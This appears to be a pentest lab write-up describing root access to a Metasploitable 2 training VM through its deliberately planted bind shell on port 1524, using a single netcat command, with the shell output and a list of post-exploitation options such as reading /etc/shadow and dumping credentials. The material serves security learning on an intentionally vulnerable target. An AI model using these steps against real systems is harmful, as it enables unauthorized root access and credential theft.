# Metasploitable 2 — Writeup #2 (Port 1524 Bind Shell)

**Target:** 192.168.56.141
**Date:** 2026-10-16
**Attacker:** Parrot OS 7.4
**Attack Vector:** Pre-installed root bind shell on port 1524

---

## Summary

Connected to an unauthenticated root shell listening on TCP port 1524. Instant root access, no exploit required.

**Privilege level achieved:** root
**Time to root:** ~2 seconds

---

## Reconnaissance

From the full-port Nmap scan:

 open bindshell Metasploitable root shell
text

The service name itself ("Metasploitable root shell") was the giveaway.

---

## Exploitation

### Command

```bash
nc 192.168.56.141 1524
```

**Result:**

```text

root@metasploitable:/# id
uid=0(root) gid=0(root) groups=0(root)
root@metasploitable:/# hostname
metasploitable

No authentication. No exploit. Instant root.
Why This Works

The Metasploitable 2 creators intentionally left a root shell bound to port 1524. It's designed as a "teaching moment" for beginner pentesters — the "too easy to be true" backdoor.

In the real world, this would be:

    A misconfigured debug service

    A leftover developer backdoor

    A compromise from a previous attacker

Always check for unusual ports running unusual services.
Post-Exploitation

    Full root shell access

    Can read /etc/shadow, /root/*, modify any file

    Could establish persistence, pivot, dump credentials

Lessons Learned

    Read the service names in Nmap output carefully — sometimes they say exactly what they are

    Unusual ports (1524, 6667, 3632) often hide easy wins on vulnerable machines

    Having a backup exploitation path is good practice — this works even if the vsftpd backdoor fails

    The simplest attack is often the one that works

Evidence

Session transcript captured above. See also scans/full-detail.* for the Nmap output.
